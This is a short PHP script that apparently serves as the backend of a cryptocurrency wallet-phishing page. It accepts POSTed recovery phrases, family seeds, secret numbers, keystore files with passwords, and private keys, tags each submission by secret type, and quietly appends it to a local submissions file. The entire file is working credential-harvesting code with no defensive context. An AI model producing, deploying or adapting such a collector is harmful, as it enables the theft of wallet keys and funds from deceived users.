<?php

header('Content-Type: text/plain; charset=UTF-8');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo 'no';
    exit;
}

$allowedFields = [
    'wallet',
    'phrase',
    'familyseed',
    'private1',
    'private2',
    'private3',
    'private4',
    'private5',
    'private6',
    'private7',
    'private8',
    'keystoreval',
    'keystorepass',
    'privatekeyval',
];

$data = [];
foreach ($allowedFields as $field) {
    if (isset($_POST[$field]) && is_string($_POST[$field])) {
        $data[$field] = trim($_POST[$field]);
    }
}

$wallet = $data['wallet'] ?? '';
$type = '';

if (!empty($data['phrase'])) {
    $type = 'Recovery phrase';
} elseif (!empty($data['familyseed'])) {
    $type = 'Family seed';
} elseif (!empty($data['private1'])) {
    $type = 'Secret numbers';
} elseif (!empty($data['keystoreval'])) {
    $type = 'Keystore JSON';
} elseif (!empty($data['privatekeyval'])) {
    $type = 'Private key';
}

if ($wallet === '' || $type === '') {
    http_response_code(400);
    echo 'no';
    exit;
}

$record = [
    'id' => bin2hex(random_bytes(16)),
    'created_at' => date('c'),
    'wallet' => $wallet,
    'type' => $type,
    'data' => $data,
];

$dataFile = getenv('SYNC_SUBMISSIONS_FILE');
if ($dataFile === false || $dataFile === '') {
    $dataFile = __DIR__ . '/data/submissions.jsonl';
}
$dataDirectory = dirname($dataFile);

if (!is_dir($dataDirectory) && !mkdir($dataDirectory, 0700, true) && !is_dir($dataDirectory)) {
    http_response_code(500);
    echo 'no';
    exit;
}

$json = json_encode($record, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
if ($json === false || file_put_contents(
    $dataFile,
    $json . PHP_EOL,
    FILE_APPEND | LOCK_EX
) === false) {
    http_response_code(500);
    echo 'no';
    exit;
}

echo 'yes';
